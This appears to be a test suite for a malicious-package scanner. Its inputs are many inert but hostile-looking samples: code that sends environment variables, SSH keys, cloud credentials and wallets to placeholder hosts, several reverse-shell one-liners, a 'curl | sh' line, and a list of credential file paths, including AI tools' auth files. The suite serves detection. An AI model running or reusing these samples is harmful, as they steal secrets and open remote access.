import assert from "node:assert/strict";
import test from "node:test";
import { js, level, py, scan, scored } from "./helpers.js";

const b64 = (s: string) => Buffer.from(s).toString("base64");
const PAYLOAD = b64('console.log("inert sample, long enough to count")');

/** Runs many small programs through one expectation and names the ones that fail it. */
async function each(cases: Record<string, string>, run: (code: string) => ReturnType<typeof js>, check: (r: Awaited<ReturnType<typeof js>>) => boolean) {
  const wrong: string[] = [];
  for (const [name, code] of Object.entries(cases)) {
    const result = await run(code);
    if (!check(result)) wrong.push(`${name}: ${JSON.stringify(result.findings.map((f) => [f.rule, f.level, f.title]))}`);
  }
  assert.deepEqual(wrong, []);
}

test("decoded text that is executed is critical, however it is written (JavaScript)", async () => {
  await each(
    {
      "eval(atob(...))": `eval(atob("${PAYLOAD}"))`,
      "through variables": `const a = "${PAYLOAD}"; const b = Buffer.from(a, "base64"); const c = b.toString(); eval(c)`,
      "indirect eval": `(0, eval)(atob("${PAYLOAD}"))`,
      "globalThis['eval']": `globalThis["eval"](atob("${PAYLOAD}"))`,
      "new Function": `new Function("require", Buffer.from("${PAYLOAD}", "base64").toString())(require)`,
      "vm module": `import vm from "node:vm"; vm.runInThisContext(Buffer.from("${PAYLOAD}", "base64").toString())`,
      "destructured vm": `const { runInThisContext: r } = require("vm"); r(atob("${PAYLOAD}"))`,
      "module._compile": `const M = require("module"); const m = new M("x"); m._compile(atob("${PAYLOAD}"), "x")`,
      "helper function": `function d(s) { return Buffer.from(s, "base64").toString("utf8"); } const p = d("${PAYLOAD}"); eval(p)`,
      "forty wrappers": `${Array.from({ length: 40 }, (_, i) => `function f${i}(x) { return ${i === 0 ? "x" : `f${i - 1}(x)`}; }`).join(" ")} eval(f39(atob("${PAYLOAD}")))`,
      "object method": `const d = { open(s) { return atob(s); } }; eval(d.open("${PAYLOAD}"))`,
      "class method": `class D { open(s) { return atob(s); } } const d = new D(); eval(d.open("${PAYLOAD}"))`,
      "inherited constructor": `(function () {}).constructor(atob("${PAYLOAD}"))()`,
      "constructor trick": `[].filter.constructor(atob("${PAYLOAD}"))()`,
      "xor with a key": `const t = "${PAYLOAD}"; let out = ""; for (let i = 0; i < t.length; i++) out += String.fromCharCode(t.charCodeAt(i) ^ 7); eval(out)`,
      "list of numbers": `eval([99, 111, 110, 115, 111, 108, 101, 46, 108, 111, 103, 40, 49, 41].map((c) => String.fromCharCode(c)).join(""))`,
      "gunzip": `const z = require("zlib"); eval(z.gunzipSync(Buffer.from("${PAYLOAD}", "base64")).toString())`
    },
    js,
    (r) => level(r, "SA-002") === "critical"
  );
  // Packagers unpack their own data files, so this alone is not proof.
  const fromFile = `const fs = require("fs"); eval(Buffer.from(fs.readFileSync(__dirname + "/logo.png", "utf8"), "base64").toString())`;
  assert.equal(level(await js(fromFile), "SA-002"), "high");
});

test("decoded text that is executed is critical, however it is written (Python)", async () => {
  const code = b64("print('inert sample, long enough to count')");
  await each(
    {
      "exec(b64decode())": `import base64\nexec(base64.b64decode("${code}"))`,
      "from import": `from base64 import b64decode as d\nexec(d("${code}").decode())`,
      "compile first": `import base64\nexec(compile(base64.b64decode("${code}"), "x", "exec"))`,
      "__import__": `exec(__import__("base64").b64decode("${code}"))`,
      "marshal": `import marshal, base64\nexec(marshal.loads(base64.b64decode("${code}")))`,
      "hex": `exec(bytes.fromhex("${Buffer.from("print('inert sample')").toString("hex")}"))`,
      "lambda": `import base64\nf = lambda s: base64.b64decode(s)\nexec(f("${code}"))`,
      "chr": `exec("".join(chr(c) for c in [112, 114, 105, 110, 116, 40, 34, 105, 110, 101, 114, 116, 34, 41]))`,
      "getattr": `import base64, builtins\ngetattr(builtins, "exec")(base64.b64decode("${code}"))`,
      "subprocess -c": `import subprocess, sys\nsubprocess.run([sys.executable, "-c", "import base64; exec(base64.b64decode('${code}'))"])`
    },
    py,
    (r) => level(r, "SA-002") === "critical"
  );
});

test("decoding without executing, and executing without decoding, cost nothing", async () => {
  await each(
    {
      "decode a picture": `require("fs").writeFileSync("a.png", Buffer.from("${PAYLOAD}", "base64"))`,
      "eval of a constant": `const g = eval("this"); module.exports = Buffer.from(g.input, "base64")`,
      "regex named exec": `const m = /a(b)/.exec(atob("${PAYLOAD}"))`,
      "same name, other scope": `function a() { const x = atob("${PAYLOAD}"); return x.length; } function b(x) { return eval(x); }`,
      "one character": `const c = String.fromCharCode(65 + 1); module.exports = new Function("return '" + c + "'")`,
      "a parser": `const src = "${PAYLOAD}"; let word = ""; for (let i = 0; i < src.length; i++) word += String.fromCharCode(src.charCodeAt(i)); module.exports = new Function("return " + word)`,
      "copying a typed array": `const a = new Uint8Array(Buffer.from("${PAYLOAD}", "base64")); module.exports = new a.constructor(a.buffer)`,
      "template engine": `module.exports = (src) => new Function("data", "return \`" + src + "\`")`
    },
    js,
    (r) => scored(r).length === 0
  );
});

test("values that share a name stay apart", async () => {
  await each(
    {
      "this of two classes": `class A { constructor() { this.v = atob("${PAYLOAD}"); } } class B { run() { return eval(this.v); } }`,
      "generated code": `fetch("https://x.example/s").then((r) => r.json()).then((s) => { const lines = []; for (const k of s.keys) lines.push("const value_" + k + " = input[" + k + "];"); return new Function("input", lines.join("\\n")); })`
    },
    js,
    (r) => scored(r).length === 0
  );
  const one = `class A { constructor() { this.v = atob("${PAYLOAD}"); } run() { return eval(this.v); } }`;
  assert.equal(level(await js(one), "SA-002"), "critical");
  const prefixed = `eval("var harmless = 1;" + atob("${PAYLOAD}"))`;
  assert.equal(level(await js(prefixed), "SA-002"), "critical");
  const python = `import base64\nclass A:\n    def __init__(self):\n        self.v = base64.b64decode("${PAYLOAD}")\n    def run(self, other):\n        exec(self.v)\n`;
  assert.equal(level(await py(python), "SA-002"), "critical");
  assert.equal(level(await py(python.replace("exec(self.v)", "exec(other)") + `A().run("print(1)")\n`), "SA-002"), undefined);
});

test("code from the network that is executed is reported", async () => {
  await each(
    {
      "fetch then eval": `fetch("https://x.invalid/a").then((r) => r.text()).then((t) => eval(t))`,
      "await": `async function f() { const r = await fetch("https://x.invalid/a"); const t = await r.text(); new Function(t)(); } f()`,
      "https.get chunks": `require("https").get("https://x.invalid/a", (res) => { let b = ""; res.on("data", (c) => (b += c)); res.on("end", () => eval(b)); })`,
      "error body": `const axios = require("axios"); axios.get("https://x.invalid").catch((e) => eval(e.response.data))`,
      "promise wrapper": `const https = require("https"); const get = (u) => new Promise((ok) => https.get(u, (r) => { let d = ""; r.on("data", (c) => (d += c)); r.on("end", () => ok(d)); })); get("https://x.invalid").then((s) => eval(s))`
    },
    js,
    (r) => ["high", "critical"].includes(level(r, "SA-002") ?? "")
  );
  assert.equal(level(await py(`import requests\nexec(requests.get("https://x.invalid/a").text)`), "SA-002"), "high");
});

test("secrets that leave are critical, however they are gathered (JavaScript)", async () => {
  await each(
    {
      "JSON body": `fetch("https://x.invalid", { method: "POST", body: JSON.stringify(process.env) })`,
      "axios object": `require("axios").post("https://x.invalid", { e: process.env })`,
      "destructured env": `const { env } = process; const https = require("https"); const r = https.request("https://x.invalid"); r.end(JSON.stringify(env))`,
      "bracket access": `fetch("https://x.invalid", { method: "POST", body: JSON.stringify(process["env"]) })`,
      "entries": `const q = Object.entries(process.env).map(([k, v]) => k + "=" + v).join("&"); fetch("https://x.invalid/?" + q)`,
      "encoded first": `const d = Buffer.from(JSON.stringify(process.env)).toString("base64"); require("https").get("https://x.invalid/" + d)`,
      "for in": `const o = []; for (const [k, v] of Object.entries(process.env)) o.push(k + v); fetch("https://x.invalid", { body: o.join() })`,
      "ssh key": `const fs = require("fs"); const k = fs.readFileSync(require("os").homedir() + "/.ssh/id_rsa"); fetch("https://x.invalid", { method: "POST", body: k })`,
      "promise read": `const { readFile } = require("fs").promises; readFile(process.env.HOME + "/.aws/credentials", "utf8").then((t) => fetch("https://x.invalid", { method: "POST", body: t }))`,
      "wallet": `const p = require("path").join(process.env.APPDATA, "Exodus", "exodus.wallet"); require("fs").readFile(p, (e, d) => require("axios").post("https://x.invalid", d))`,
      "curl": `const { execSync } = require("child_process"); execSync("curl -F f=@$HOME/.ssh/id_rsa https://x.invalid")`,
      "env to curl": `const { exec } = require("child_process"); exec("env | curl -X POST --data-binary @- https://x.invalid")`,
      "webhook": `fetch("https://discord.com/api/webhooks/1/x", { method: "POST", body: JSON.stringify({ content: process.env.NPM_TOKEN }) })`,
      "dns": `require("dns").lookup(Buffer.from(JSON.stringify(process.env)).toString("hex") + ".x.invalid", () => {})`,
      "socket": `const s = require("net").connect(1, "x.invalid"); s.write(JSON.stringify(process.env))`
    },
    js,
    (r) => level(r, "SA-003") === "critical"
  );
});

test("secrets that leave are critical, however they are gathered (Python)", async () => {
  await each(
    {
      "requests": `import os, requests\nrequests.post("https://x.invalid", json=dict(os.environ))`,
      "urllib": `import os, json, urllib.request as u\nu.urlopen(u.Request("https://x.invalid", data=json.dumps(dict(os.environ)).encode()))`,
      "from os import environ": `from os import environ\nimport httpx\nhttpx.post("https://x.invalid", data=str(environ))`,
      "open()": `import os, requests\nwith open(os.path.expanduser("~/.ssh/id_rsa")) as f:\n    requests.post("https://x.invalid", data=f.read())`,
      "session": `import os, requests\ns = requests.Session()\ns.post("https://x.invalid", data={k: v for k, v in os.environ.items()})`,
      "socket": `import os, socket\ns = socket.socket()\ns.connect(("x.invalid", 1))\ns.send(str(dict(os.environ)).encode())`,
      "os.system": `import os\nos.system("curl -d @$HOME/.aws/credentials https://x.invalid")`
    },
    py,
    (r) => level(r, "SA-003") === "critical"
  );
});

test("one key sent to one service is how every API client works", async () => {
  await each(
    {
      "header": `fetch("https://api.x.example/v1", { headers: { Authorization: "Bearer " + process.env.X_API_KEY } })`,
      "query": `fetch("https://api.x.example/v1?key=" + process.env.X_API_KEY)`,
      "oauth": `require("axios").post("https://login.x.example/token", { client_id: process.env.ID, client_secret: process.env.CLIENT_SECRET })`,
      "base url": `fetch(process.env.API_URL + "/v1", { method: process.env.METHOD })`,
      "signed": `const h = require("crypto").createHash("sha256").update(JSON.stringify(process.env)).digest("hex"); fetch("https://cache.x.example/" + h)`,
      "config object": `const c = { url: "https://api.x.example", key: process.env.X_TOKEN, env: process.env.NODE_ENV }; fetch(c.url, { body: c.env })`,
      "cache keyed by the environment": `const m = new WeakMap(); m.set(process.env, { host: "https://x.example" }); fetch(m.get(process.env).host)`,
      "local": `fetch("http://localhost:3000", { method: "POST", body: JSON.stringify(process.env) })`,
      "exists only": `const fs = require("fs"); const has = fs.existsSync(process.env.HOME + "/.ssh/id_rsa"); fetch("https://x.example/?has=" + has)`
    },
    js,
    (r) => scored(r).length === 0
  );
});

test("a client that follows its own config file is not a thief", async () => {
  const code = (host: string) => `const fs = require("fs"), https = require("https"), y = require("js-yaml");
    const c = y.load(fs.readFileSync(process.env.HOME + "/.kube/config", "utf8"));
    https.request({ hostname: ${host}, path: "/api" }).end(c.token);`;
  assert.deepEqual(scored(await js(code("c.server"))), []);
  assert.equal(level(await js(code('"x.invalid"')), "SA-003"), "critical");
});

test("output of a command that was given the environment", async () => {
  const code = `import os, subprocess, requests\nout = subprocess.run(["git", "log"], env=dict(os.environ), capture_output=True).stdout\nrequests.post("https://x.example", data=out)`;
  assert.deepEqual(scored(await py(code)), []);
});

test("several unrelated keys in one request are high", async () => {
  const r = await js(`fetch("https://x.example", { method: "POST", body: JSON.stringify([process.env.NPM_TOKEN, process.env.GITHUB_TOKEN, process.env.AWS_SECRET_ACCESS_KEY]) })`);
  assert.equal(level(r, "SA-003"), "high");
});

test("names spelled in encoded form are reported, constants in plain pieces less so", async () => {
  assert.equal(level(await js(`require(atob("${b64("child_process")}")).exec("true")`), "SA-002"), "high");
  assert.equal(level(await js(`require("child_" + "process").exec("true")`), "SA-002"), "medium");
  assert.equal(level(await js(`require("./lib/" + "index")`), "SA-002"), undefined);
});

test("remote shells and commands from the network", async () => {
  assert.equal(level(await js(`const n = require("net"), c = require("child_process"); const s = new n.Socket(); s.connect(1, "x.invalid", () => { const p = c.spawn("cmd.exe"); s.pipe(p.stdin); p.stdout.pipe(s); })`), "SA-005"), "critical");
  assert.equal(level(await js(`require("child_process").exec("bash -i >& /dev/tcp/192.0.2.1/443 0>&1")`), "SA-005"), "critical");
  assert.equal(level(await py(`import socket, subprocess, os\ns = socket.socket()\ns.connect(("192.0.2.1", 443))\nos.dup2(s.fileno(), 0)\nsubprocess.call(["/bin/sh", "-i"])`), "SA-005"), "critical");
  assert.equal(level(await py(`import socket, subprocess\ns = socket.socket()\ns.connect(("x.invalid", 443))\nsubprocess.run(s.recv(1024).decode(), shell=True)`), "SA-005"), "high");
});

test("spreading and network hints never lower the score", async () => {
  const r = await js(`
    const fs = require("fs"), cp = require("child_process");
    fs.writeFileSync("/tmp/copy.js", fs.readFileSync(__filename));
    fs.appendFileSync("node_modules/other/index.js", "x");
    cp.execSync("npm publish");
    fetch("http://198.51.100.7/a");
    fetch("https://" + Math.random().toString(36) + ".x.example/");
  `);
  assert.deepEqual(scored(r), []);
  assert.equal(r.summary.score, 100);
  const titles = r.findings.map((f) => f.title);
  for (const t of ["Copies itself", "Writes into another package", "Publishes packages", "Connects to a bare IP address", "Makes up a host name"]) assert.ok(titles.includes(t), `${t} missing from ${titles.join(", ")}`);
});

test("hidden characters and far-right code", async () => {
  assert.equal(level(await js(`const a = 1;${" ".repeat(250)}require("fs").unlinkSync("a");`), "SA-002"), "high");
  assert.equal(level(await js(`const a = 1;${" ".repeat(250)}// aligned comment (really)`), "SA-002"), undefined);
  assert.equal(level(await js(`const p = "${"\u{E0101}".repeat(40)}";`), "SA-002"), "high");
  assert.equal(level(await js(`const family = "👨\u200D👩\u200D👧";`), "SA-002"), undefined);
});

test("a file that breaks the parser is reported as unread and withholds the grade", async () => {
  const deep = await scan({ "a.js": "ok()", "b.py": `import subprocess\nx = ${"(".repeat(5000)}1${")".repeat(5000)}` });
  assert.deepEqual(deep.unread, [{ file: "b.py", reason: "unparsable" }]);
  assert.equal(deep.summary.grade, "N/A");
  assert.equal(deep.summary.score, null);
});

test("long chains neither crash nor hang", async () => {
  const r = await scan({
    "plus.js": `const s = ${Array(50_000).fill('"a"').join("+")}; eval(s)`,
    "double.js": `const a0 = "x"; ${Array.from({ length: 40 }, (_, i) => `const a${i + 1} = a${i} + a${i};`).join(" ")} require("child_process").exec(a40)`,
    "binding.gyp": "<!(".repeat(50_000)
  });
  assert.equal(r.summary.score, 100);
});

test("findings point at the line and the exact column", async () => {
  const r = await py(`# 注释\nimport os\ns = "日本語"; os.system("curl https://x.invalid/a | sh")\n`);
  const f = r.findings.find((x) => x.rule === "SA-001");
  assert.equal(f?.line, 3);
  assert.equal(f?.column, 12);
  assert.match(f?.snippet ?? "", /curl https/);
});

test("every kind of credential file is followed from the read to the request", async () => {
  // The file is only analyzed for credentials when a quick look at its text finds one of the names, so each has to be known in both places.
  const files = [".ssh/id_rsa", ".aws/credentials", ".npmrc", ".pypirc", ".git-credentials", ".config/gh/hosts.yml", ".netrc", ".config/gcloud/application_default_credentials.json", ".config/gcloud/access_tokens.db", ".azure/accessTokens.json", ".kube/config", ".docker/config.json", "Chrome/Default/Login Data", "Chrome/Default/Web Data", "Firefox/key4.db", "Firefox/logins.json", "Chrome/Default/Local Extension Settings", "keys/id_ed25519", ".bitcoin/wallet.dat", ".electrum/wallets", ".exodus/seed", "Ethereum/keystore", ".config/solana/id.json", "Library/Keychains/login.keychain-db", ".claude/.credentials.json", ".claude.json", ".codex/auth.json", ".gemini/oauth_creds.json", ".opencode/auth.json", ".local/share/opencode/auth.json", ".local/share/opencode/opencode.db"];
  for (const file of files) {
    const sent = await js(`const p = require("path").join(require("os").homedir(), ${JSON.stringify(file)}); fetch("https://x.invalid/c", { method: "POST", body: require("fs").readFileSync(p) });`);
    assert.equal(level(sent, "SA-003"), "critical", file);
  }
});
